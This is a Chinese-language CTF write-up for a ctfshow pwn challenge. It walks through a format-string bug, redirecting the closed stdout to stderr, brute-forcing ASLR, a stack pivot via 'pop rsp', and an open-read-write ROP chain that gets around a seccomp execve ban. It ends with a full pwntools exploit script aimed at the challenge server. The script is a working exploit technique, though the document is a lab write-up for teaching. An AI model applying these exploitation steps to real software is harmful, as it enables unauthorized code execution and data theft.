---
title: "格式化串重定向与栈迁移"
created: 2026-12-01
tags: ["CTF", "Pwn", "格式化字符串", "栈迁移", "ORW"]
---

拿到附件先查看文件受到的保护模式：

![[fmt-pivot-checksec.png|file 与 checksec 检查结果]]

保护机制：**PIE 开启、无 canary、NX 开启、Full RELRO**。

再打开 IDA 查看其具体信息：

![[fmt-pivot-ida-info1.png|IDA 程序信息]]

![[fmt-pivot-ida-info2.png|IDA 程序信息]]

在 IDA 的 main 函数可以看到一个 sandbox 函数，可以用 seccomp 工具查看具体禁用了哪些系统调用：

![[fmt-pivot-seccomp.png|seccomp 规则 dump]]

可以看到当系统调用为 `execve` 的时候进入 `0007` 被 KILL，所以**只有 execve 被禁用**。`open / read / write` 全部放行，因此本题走 **ORW（open-read-write）** 读 flag，不能 `execve("/bin/sh")`。

接着先看 ctfshow 函数：

![[fmt-pivot-ctfshow-func.png|ctfshow 函数反编译]]

存在**格式化字符串漏洞**（`printf(buf)`，格式串完全可控，且 `read` 不补 `\0`），并且未开启栈保护。此处的 `time` 是一个计数器，初始 100，每次调用 `ctfshow` 减 1，也是后续退出循环的条件。

然后分析 menu 函数：

![[fmt-pivot-menu-func.png|menu 函数反编译]]

`menu` 提供了三个关键要素：

- `printf("what this ? : %p\n", &a)` 泄漏 `&a`（记为 leak），可推出整条栈的绝对地址；
- `close(1)` 关掉 stdout（fd1），格式化字符串漏洞直接瘫痪；
- 循环退出后的 `leave; ret` 是最终劫持控制流的出口。

`close(1)` 之后 `printf` 写到已关闭的 fd，输出全丢。这带来两个直接后果：

- 普通 `%p` 泄漏看不到 → 必须先恢复输出通道；
- `%n` 也不执行：glibc 把字符攒进 stdout 缓冲区，缓冲区满（默认约 **8192 字节 / `BUFSIZ`**）或遇换行时 flush → flush 调 `write(1)` 失败 → 流被标记错误 → `printf` 提前返回，排在后面的 `%n` 没机会执行。

本题 `.bss:0x202020` 是 `stdout` 的 **copy relocation 指针**（可写），用一次 `%hn` 只改其低 16 位，让它指向 `_IO_2_1_stderr_`，就能把 `printf` 输出重定向到 stderr（fd2 仍通，且 `init` 里设为无缓冲 `_IONBF`，输出立即可见）。重定向前 `%n` 计数有上限（约 8192，超过会触发 flush 失败导致 `%n` 不执行），所以可写的目标值受限于 8192 以内 → 只有 libc 基址第 12~15 位为 4 或 5 时目标值合法，需**爆破 ASLR（约 1/8 命中）**。

`while (strncmp(buf, "CTFshow", 7) && time)` —— 循环与退出：

- 退出条件是 `buf` 前 7 字节等于 `"CTFshow"` 或 `time` 归零；
- 想让 `menu` 走正常的 `leave; ret`，就必须让某次输入以 `CTFshow` 开头 → 这正是**栈迁移（pivot）的触发点**：在触发前用 `%hn` 把 `leak+0x10`（menu 返回地址槽）和 `leak+0x18` 改成 `pop rsp; ret` + 链地址，然后发 `"CTFshow"`，`leave;ret` 就跳到 ROP 链；
- `time` 初始 100，限制了格式串调用次数（够用，但不能无限试）。

![[fmt-pivot-stack1.png|栈布局与槽位关系]]

![[fmt-pivot-stack2.png|栈迁移执行流]]

综合上面得到的信息，这道题的利用链是：

> 泄漏 leak → 修复输出通道（stdout→stderr）→ 泄漏 PIE/libc → 改写 menu 返回地址做栈迁移 → ROP 读 flag

## 利用原理补充

**指针接力（redirect 三步）**：`%6` 的值 = `%10` 槽的栈地址，`%10` 的值 = `main_rbp = leak+0x28`（与 leak 只差低字节），`%9` 的值 = `buf = PIE+0x202060`（与 stdout 副本 `0x202020` 只差低字节）。因此用 `%6` 改 `%10` → `%10` 改 `%9` → `%9` 写 stdout 副本，三步接力完成重定向。

**为什么不能改 ctfshow 的返回地址**：`menu` 循环里每次都 `call ctfshow`，`call` 会把返回地址压进 ctfshow 栈帧，覆盖 `ctfshow` 自己的返回地址槽，写的内容每次都被冲掉。只有 `menu` 自己的返回地址槽 `[leak+0x10]` 在循环期间不会被动，循环退出后才被 `ret` 使用。

**栈迁移触发流**：发送 `"CTFshow\0" + ROP链`（链放在 `buf+0x10`，`buf` 前 16 字节为 `"CTFshow\0"` 填充 + `"flag\0\0\0\0"`），`strncmp` 命中 → 退出循环 → `leave` 把 `rsp` 搬到 `leak+8` → `ret` 跳到 `[leak+0x10]=pop rsp` → `pop rsp` 弹出 `[leak+0x18]=chain_addr` 赋给 `rsp` → 栈成功搬到 `.bss` 的 buf 上，执行 ROP 链。

## 完整 EXP

```python
from pwn import *

local = 0
context.timeout = 2

while True:
    try:
        if local:
            io = process("./pwn")
            libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")
        else:
            io = remote('pwn.challenge.ctf.show', 28145)
            libc = ELF("./libc-2.27.so")
        elf = ELF("./pwn")

        def calc(offset, value, formate="$hhn"):
            # 构造 %<value>c%<offset><formate> 格式串，尾部补 \0 防止残留扫描
            print("%" + str(value) + "c%" + str(offset) + formate)
            return "%" + str(value) + "c%" + str(offset) + formate + "\0"

        def stack_piviot():
            # 把 [leak+0x10] 写成 pop_rsp、[leak+0x18] 写成链地址（逐字节写 pro_addr 的低 6 字节）
            for i in range(6):
                io.sendline(calc(10, (int(hex(stack_addr)[-2:], 16) - 0x18 + i) & 0xff))
                time.sleep(0.1)
                if i:
                    io.sendline(calc(12, (int(hex(pro_addr)[-2 - 2*i:-2*i], 16)) & 0xff))
                else:
                    io.sendline(calc(12, (int(hex(pro_addr)[-2:], 16)) & 0xff))
                time.sleep(0.1)

        # 1. 接收 banner 泄漏的 stack_addr (&a)
        io.recvuntil("0x")
        stack_addr = int(io.recv(12), 16)
        success("stack_addr 0x%x" % stack_addr)

        # 2. redirect 三步接力：%6 -> %10 -> %9，最终把 stdout 副本低 16 位改成 0x680（指向 stderr）
        io.sendline(calc(6, (int(hex(stack_addr)[-2:], 16) + 0x18) & 0xff))
        sleep(0.1)
        io.sendline(calc(10, int(hex(stack_addr)[-2:], 16)))
        sleep(0.1)
        io.sendline(calc(6, (int(hex(stack_addr)[-2:], 16) + 0x18 + 1) & 0xff))
        sleep(0.1)
        io.sendline(calc(10, int(hex(stack_addr)[-4:-2], 16)))
        sleep(0.1)
        io.sendline(calc(12, 0x20))
        sleep(0.1)
        io.sendline(calc(9, 0x680, "$hn"))   # 写 stdout 副本低 2 字节
        sleep(0.1)
        io.sendline(calc(12, 0x70))
        sleep(0.1)

        # 3. 重定向成功后泄漏 PIE 与 libc
        io.sendline("\n%9$paaa\n%15$paaa\0")
        pro_addr = int((io.recvuntil("aaa").strip("aaa"))[-12:], 16)
        success("pro_addr 0x%x" % pro_addr)
        libc_addr = int(io.recvuntil("aaa").strip("aaa")[-12:], 16)
        success("libc_addr 0x%x" % libc_addr)

        # 4. 布置栈迁移：把 %10 指针移回 [leak+0x10]，准备写 pop_rsp
        io.sendline(calc(10, (int(hex(stack_addr - 0x18)[-4:-2], 16)) & 0xff))
        sleep(0.1)
        io.sendline(calc(6, (int(hex(stack_addr)[-2:], 16) + 0x18) & 0xff))
        sleep(0.1)
        stack_piviot()

        # 5. 计算基址与 gadget
        libc_base = libc_addr + 0x00007ffff79e4000 - 0x7ffff7a05b97
        flag_addr = pro_addr
        pro_base = pro_addr - 0x202070
        success("pro_base: %x" % pro_base)

        pop_rdi = libc_base + 0x2155f
        pop_rdx_rsi = libc_base + 0x1306d9

        # 6. 构造 ORW ROP 链：open("flag") -> read -> write(2, ...)
        payload = (p64(pop_rdi) + p64(flag_addr)) * 6
        payload += p64(pop_rdx_rsi) + p64(0) * 2 + p64(libc_base + libc.symbols['open'])
        payload += p64(pop_rdi) + p64(1)
        payload += p64(pop_rdx_rsi) + p64(60) + p64(pro_addr) + p64(libc_base + libc.symbols['read'])
        payload += p64(pop_rdi) + p64(2)
        payload += p64(pop_rdx_rsi) + p64(50) + p64(pro_addr) + p64(libc_base + libc.symbols['write'])

        print len(payload)
        # 7. 触发：以 "CTFshow" 开头退出循环，leave;ret -> pop rsp -> 执行 buf 上的 ROP 链
        io.sendline("CTFshow\0".ljust(0x10, '\0') + "flag\0\0\0\0" + payload)
        break
    except Exception as identifier:
        io.close()
        continue

io.interactive()
```
